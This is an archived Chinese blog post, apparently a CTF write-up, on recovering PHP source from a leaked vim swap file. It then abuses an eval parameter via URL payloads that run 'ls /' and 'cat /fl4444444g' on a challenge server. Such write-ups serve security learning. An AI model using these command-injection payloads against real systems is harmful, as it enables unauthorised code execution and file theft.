---
title: '[WebSec 信息泄露] php eval 与 vim 的临时交换文件'
author: i
blog_name: Zoee
blog_url: https://i.cauchy.top/
source_url: https://i.cauchy.top/2023/08/php-eval
published_at: '2023-08-31'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- web
- Fun
summary: '题目提示 vim 异常退出, 于是下载 .index.php.swp 进而通过 vim -r index.php.swp 恢复出如下代码 对源码分析后的 payload : ls 根目录 1'
license: 版权归原作者所有
content_hash: sha256:33030dcb6547d985d2f309923069470b0df19f44f98463836a01b3a019091a1b
---

> **原文标题**：[WebSec 信息泄露] php eval 与 vim 的临时交换文件
> **作者 / 博客**：i（[Zoee](https://i.cauchy.top/)）
> **原文链接**：<https://i.cauchy.top/2023/08/php-eval>
> **发布日期**：2023-08-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

August 31, 2023

[#web](/tags/web/)
[#Fun](/tags/Fun/)

2 min read

题目提示 `vim` 异常退出, 于是下载 `.index.php.swp` 进而通过 `vim -r index.php.swp` 恢复出如下代码

![](./images/01.webp)

对源码分析后的 `payload` :
`ls` 根目录

```gdscript3
http://124.221.34.13:50004/?cnss@30fc5b20a309996f3ab12662e3c4ac932c08db7f=$cmd%20=%20%27ls%20/%27;exec($cmd,%20$result,%20$var);var_dump($result);var_dump($var);
```

发现有 `fl4444444g` 这个可疑文件
`cat` flag

```gdscript3
http://124.221.34.13:50004/?cnss@30fc5b20a309996f3ab12662e3c4ac932c08db7f=$cmd%20=%20%27cat%20/fl4444444g%27;exec($cmd,%20$result,%20$var);var_dump($result);var_dump($var);
```

[#web](/tags/web/)
[#Fun](/tags/Fun/)

### Similar articles:

- [buuCTF WEB方向刷题(熟悉 Yakit)](/2023/07/buuctf-web/)
- [SGMW(上汽五菱) CTF](/2023/06/sgmw-ctf/)
- [LG TV 和 Mac 的显示兼容问题(开启 4k@120hz 10bit)](/2023/07/lg4k120hz-in-m1/)
- [PWNable.kr 肥肠适合初学者](/2023/07/pwnablekr/)
- [校园网研究](/2023/05/edu-net-research/)
